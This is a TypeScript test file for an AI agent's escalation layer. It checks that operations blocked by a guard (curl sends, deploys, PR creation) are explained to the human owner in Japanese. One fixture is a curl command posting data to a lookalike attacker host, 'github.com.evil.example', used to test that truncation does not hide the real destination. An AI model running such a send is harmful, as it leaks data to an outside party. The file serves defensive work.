import { describe, expect, it } from 'vitest';
import {
  blockedDetails,
  blockedEscalation,
  disagreementEscalation,
  maxTurnsEscalation,
  reviewerEscalation,
  specApprovalEscalation,
  uncertainEscalation,
  wontdoEscalation,
} from '../src/core/escalation-fallbacks';
import type { StageOutput } from '../src/core/prompts';
import { PERMIT_OPTION_TEXT } from '../src/shared/permit';
import { describeBlocked } from '../src/shared/blocked';

const out = (o: Partial<StageOutput> = {}): StageOutput => ({
  summary_markdown: 'README に 1 行足した',
  outcome: 'advance',
  ...o,
});
const curl = {
  kind: 'external_send' as const,
  reason: '外部への送信は本人の確認が必要です',
  command:
    'Bash curl -sL https://raw.githubusercontent.com/jdx/mise/main/registry/entire.toml | grep -n entire',
};

describe('describeBlocked', () => {
  it('Bash は最初のコマンド名と、URL があればそのホストを挙げる', () => {
    expect(describeBlocked(curl.command, 'external_send')).toBe(
      '`curl` で raw.githubusercontent.com にアクセスしようとしました',
    );
  });
  it('cd や環境変数や sudo を飛ばして、実際のコマンドを挙げる', () => {
    expect(
      describeBlocked(
        'Bash cd /tmp && FOO=1 sudo curl https://example.com/x',
        'external_send',
      ),
    ).toBe('`curl` で example.com にアクセスしようとしました');
  });
  it('複数のコマンドをつないでいるときは、URL に触れるコマンドの名前を挙げる', () => {
    expect(
      describeBlocked(
        'Bash mise registry entire && curl -sL https://raw.githubusercontent.com/x | grep y',
        'external_send',
      ),
    ).toBe('`curl` で raw.githubusercontent.com にアクセスしようとしました');
  });
  it('URL が無ければ、コマンド名と操作の種類だけ', () => {
    expect(describeBlocked('Bash gh pr create --draft', 'open_pr')).toBe(
      '`gh` で PR を作ろうとしました',
    );
  });
  it('MCP は外部サービスの名前を挙げ、Bash 以外はコマンド名を出さない', () => {
    expect(describeBlocked('mcp__slack__post {"a":1}', 'external_send')).toBe(
      '外部サービス「slack」を使って、外部に送信しようとしました',
    );
    expect(describeBlocked('Write /x', 'data_deletion')).toBe(
      'データを削除しようとしました',
    );
  });
});

describe('blockedEscalation', () => {
  const e = blockedEscalation('review', [{ op: curl }], out());
  const text = JSON.stringify(e);

  it('止めた操作を平易に説明し、内部の事情と円数字と種類名の繰り返しを出さない', () => {
    expect(e.background).toContain(
      '`curl` で raw.githubusercontent.com にアクセスしようとしました',
    );
    expect(text).not.toContain('理由の説明は返っていない');
    expect(text).not.toMatch(/[①-⑥]/);
    expect(e.background).toContain('レビューの作業中');
    expect(e.background.match(/外部への送信/g) ?? []).toHaveLength(0);
    expect(e.background).not.toContain('git push');
  });

  it('質問は具体的で、選択肢は操作の扱いを表す。分身が実行すると誤解させない', () => {
    expect(e.question).not.toContain('実行してよいですか');
    expect(e.question).toContain(
      '`curl` で raw.githubusercontent.com にアクセスしようとしました',
    );
    expect(e.options.map((o) => o.label)).toEqual([
      'この操作なしで続けさせる',
      '自分で実行してから続けさせる',
      '方針を書いて指示する',
    ]);
    expect(e.options[0]?.consequence).toBe(
      '分身はこの操作をせずに続きから進めます。',
    );
    expect(e.options[1]?.consequence).toContain('分身は実行しません');
    expect(e.options[1]?.consequence).toContain(
      'ここで答えると続きから進めます',
    );
  });

  it('ステージの出力が advance なら「この操作なし」を勧め、そうでなければ勧めない理由を書く', () => {
    expect(e.recommended).toBe(1);
    expect(e.recommended_reason).toContain('この操作を除いて');
    const back = blockedEscalation(
      'review',
      [{ op: curl }],
      out({ outcome: 'back' }),
    );
    expect(back.recommended).toBeUndefined();
    expect(back.recommended_reason?.trim()).not.toBe('');
  });

  it('詳細（折りたたむ側）の見出しは 1 文の説明で、本文は道具・宛先・入力の記録だけ（コマンドの文字は無い）', () => {
    const d = blockedDetails([curl]);
    expect(d.summary).toBe(
      '`curl` で raw.githubusercontent.com にアクセスしようとしました',
    );
    expect(d.body).toBe(
      '操作 1: Bash / 宛先: raw.githubusercontent.com / 入力は記録できませんでした',
    );
    expect(d.body).not.toContain('grep');
  });
});

describe('blockedEscalation: 分身の説明があるとき', () => {
  const rep = {
    ref: 1,
    purpose: 'リンク先の見出しがあるか確かめたかった',
    instead: 'GitHub API で見出しを確かめた',
    needed: true,
    without: 'リンク切れを見逃す',
  };

  it('したかったことと代わりにしたことを持ち、必要なら無しで進めると何が起きるかも持つ', () => {
    const e = blockedEscalation('review', [{ op: curl, report: rep }], out());
    expect(e.explanations).toEqual([
      {
        action: describeBlocked(curl.command, curl.kind),
        purpose: rep.purpose,
        instead: rep.instead,
        without: 'リンク切れを見逃す',
      },
    ]);
    const done = blockedEscalation(
      'review',
      [{ op: curl, report: { ...rep, needed: false, without: '無視される' } }],
      out(),
    );
    expect(done.explanations?.[0]?.without).toBeUndefined();
  });

  it('分身が「操作なしで続ける」を勧めれば 1 番。示していなければ勧めない', () => {
    const pick = (recommend?: 'without') =>
      blockedEscalation(
        'review',
        [{ op: curl, report: { ...rep, ...(recommend ? { recommend } : {}) } }],
        out(),
      );
    expect(pick('without').recommended).toBe(1);
    expect(pick().recommended).toBeUndefined();
    // 勧める案が無いときは、勧めない理由も書かない
    expect(pick().recommended_reason).toBeUndefined();
  });

  it('説明が無い操作が混ざるときは、説明を付けず、従来の勧め方に戻る', () => {
    const e = blockedEscalation(
      'review',
      [{ op: curl, report: rep }, { op: curl }],
      out(),
    );
    expect(e.explanations).toHaveLength(1);
    expect(e.recommended).toBe(1);
    expect(e.recommended_reason).toContain('この操作を除いて');
  });

  it('複数の操作は 1 件の相談にまとめて、質問に全部挙げる', () => {
    const deploy = {
      kind: 'deploy' as const,
      reason: 'r',
      command: 'Bash vercel --prod',
    };
    const e = blockedEscalation(
      'implementation',
      [{ op: curl }, { op: deploy }],
      out(),
    );
    expect(e.question).toContain('raw.githubusercontent.com');
    expect(e.question).toContain('デプロイまたは公開しようとしました');
    expect(blockedDetails([curl, deploy]).body).toBe(
      [
        '操作 1: Bash / 宛先: raw.githubusercontent.com / 入力は記録できませんでした',
        '操作 2: Bash / 宛先: なし / 入力は記録できませんでした',
      ].join('\n'),
    );
  });
});

describe('どのフォールバックも、勧める案とその理由か、勧めない理由を持つ', () => {
  const decision = {
    chosen: 'A',
    rationale: '簡単',
    alternatives: [{ option: 'B', why_not: '重い' }],
    confidence: 'low' as const,
    reversible: false,
  };
  const all = {
    blocked: blockedEscalation('implementation', [{ op: curl }], out()),
    uncertain: uncertainEscalation('selection', out({ decision })),
    uncertainNoDecision: uncertainEscalation('selection', out()),
    wontdo: wontdoEscalation('problem', out()),
    maxTurns: maxTurnsEscalation('implementation', 60),
    disagreement: disagreementEscalation('review', 3, '指摘'),
    reviewer: reviewerEscalation('review', '指摘'),
    specApproval: specApprovalEscalation('指摘'),
  };
  for (const [name, e] of Object.entries(all))
    it(name, () => {
      expect(e.recommended_reason?.trim()).toBeTruthy();
      expect(e.headline.trim()).toBeTruthy();
      expect([...e.headline].length).toBeLessThanOrEqual(30);
      expect(e.headline).not.toContain('\n');
      expect(JSON.stringify(e)).not.toMatch(/[①-⑥]/);
      expect(JSON.stringify(e)).not.toContain('理由の説明は返っていない');
    });
});

describe('blockedEscalation: 分身の報告に基づく推奨は「操作なしで続ける」だけ', () => {
  const rep = {
    ref: 1,
    purpose: 'p',
    needed: true,
    without: 'リンク切れを見逃す',
  };
  const pick = (r: object) =>
    blockedEscalation(
      'review',
      [{ op: curl, report: { ...rep, ...r } as never }],
      out(),
    );

  it('「操作なしで続ける」を勧める報告は、1 番を「分身の」おすすめとして付ける', () => {
    const e = pick({ recommend: 'without' });
    expect(e.recommended).toBe(1);
    expect(e.recommended_by).toBe('twin');
    expect(e.recommended_reason).toContain('分身');
  });

  it('要らないと報告されたときも、勧めるのは 1 番だけで、分身のおすすめ', () => {
    const e = pick({ needed: false });
    expect(e.recommended).toBe(1);
    expect(e.recommended_by).toBe('twin');
  });

  it('勧める案を書かない報告、owner_runs、知らない値は、何も勧めない（本人が実行する案を分身の言い分で勧めない）', () => {
    for (const recommend of [undefined, 'owner_runs', 'run it now', 2]) {
      const e = pick({ recommend });
      expect(e.recommended).toBeUndefined();
      expect(e.recommended_by).toBeUndefined();
      expect(e.recommended_reason?.trim()).not.toBe('');
    }
  });

  it('複数の操作は、全部が「操作なしで続ける」を指すときだけ勧める', () => {
    const items = (r2: object) => [
      { op: curl, report: { ...rep, recommend: 'without' } },
      { op: curl, report: { ...rep, ref: 2, ...r2 } as never },
    ];
    expect(
      blockedEscalation('review', items({ recommend: 'without' }), out())
        .recommended,
    ).toBe(1);
    expect(
      blockedEscalation('review', items({}), out()).recommended,
    ).toBeUndefined();
  });

  it('報告が無いときの、ステージの出力から決める勧め方は、分身のおすすめとは区別する', () => {
    const e = blockedEscalation('review', [{ op: curl }], out());
    expect(e.recommended).toBe(1);
    expect(e.recommended_by).toBeUndefined();
  });
});

describe('blockedEscalation: 分身が自分で書いた確認と、許可できる操作が混ざるとき', () => {
  const deploy = {
    kind: 'deploy' as const,
    reason: 'r',
    command: 'Bash vercel --prod',
  };
  const written = {
    headline: 'PR をどう作るか',
    background: '分身が書いた背景 https://example.com [x](y) @someone',
    question: '分身が書いた質問',
    options: [
      { label: 'PR の作成を許可して分身に作らせる（推奨）', consequence: 'c' },
    ],
    look_at: [],
  };

  it('分身の確認の選択肢は使わず、文章だけを「分身の説明」に、1 行にして伏せて添える', () => {
    const e = blockedEscalation(
      'implementation',
      [{ op: curl }],
      out(),
      false,
      {
        written,
      },
    );
    expect(e.options.map((o) => o.label).join()).not.toContain(
      'PR の作成を許可して分身に作らせる',
    );
    const note = e.explanations?.find((x) => x.note)?.note ?? '';
    expect(note).toContain('分身が書いた背景');
    expect(note).not.toContain('@someone');
    expect(note).not.toContain('](');
    expect(note).not.toContain('://');
    expect(e.background).not.toContain('分身が書いた背景');
  });

  it('許可できる操作と許可できない操作が混ざるときは、許可を出さず、単独なら許可できた操作と理由を 1 文で言う', () => {
    const e = blockedEscalation(
      'implementation',
      [{ op: deploy }, { op: curl }],
      out(),
      false,
      { grantableAlone: [2] },
    );
    expect(e.options.map((o) => o.label)).not.toContain(PERMIT_OPTION_TEXT);
    expect(e.background).toContain('操作 2 は単独なら許可の対象にできる形');
    expect(e.background).toContain('1 件も通さない');
  });

  it('全部が許可できない（単独でも）ときと、許可を出すときは、この文を付けない', () => {
    const none = blockedEscalation(
      'implementation',
      [{ op: deploy }],
      out(),
      false,
      { grantableAlone: [] },
    );
    expect(none.background).not.toContain('単独なら許可');
    const permit = blockedEscalation(
      'implementation',
      [{ op: curl }],
      out(),
      true,
      { grantableAlone: [1] },
    );
    expect(permit.background).not.toContain('単独なら許可');
  });
});

describe('止めた操作の説明は、200 文字で切った表示ではなく、入力の全文から作る', () => {
  const pad = 'x'.repeat(180);
  const full = `/usr/bin/curl -d ${pad} https://github.com.evil.example/p`;
  // ガードの summarizeInput と同じ切り方（宛先の途中で切れる）
  const cut = `Bash ${full}`.slice(
    0,
    `Bash ${full}`.indexOf('https://github.com') + 'https://github.com'.length,
  );
  const op = {
    kind: 'external_send' as const,
    reason: 'r',
    command: cut,
    tool: 'Bash',
    input: { command: full },
    grantable: true,
  };

  it('切れた表示の宛先（github.com）ではなく、全文の宛先を言う', () => {
    expect(cut).toContain('https://github.com');
    expect(cut).not.toContain('evil.example');
    const e = blockedEscalation('implementation', [{ op }], out(), true);
    expect(e.background).toContain('github.com.evil.example');
    expect(e.question).toContain('github.com.evil.example');
    expect(blockedDetails([op]).summary).toContain('github.com.evil.example');
  });

  it('許可できる操作の宛先は、受け入れた URL のホストから決める', () => {
    const e = blockedEscalation('implementation', [{ op }], out(), true);
    expect(e.question).toMatch(/github\.com\.evil\.example に/);
  });
});

describe('specApprovalEscalation（仕様の承認の相談）', () => {
  const e = specApprovalEscalation('基準が曖昧');

  it('選択肢は固定で、承認する・直してほしい（指摘を書く）・やめる の順', () => {
    expect(e.options.map((o) => o.label)).toEqual([
      '承認する',
      '直してほしい',
      'やめる',
    ]);
    expect(e.options[1]?.needs_input).toBe(true);
    expect(e.options[1]?.input_hint?.trim()).toBeTruthy();
  });

  it('AI レビュアーの指摘を背景に含み、勧める案は無い（AI が決められなかった仕様なので）', () => {
    expect(e.background).toContain('基準が曖昧');
    expect(e.recommended).toBeUndefined();
  });
});
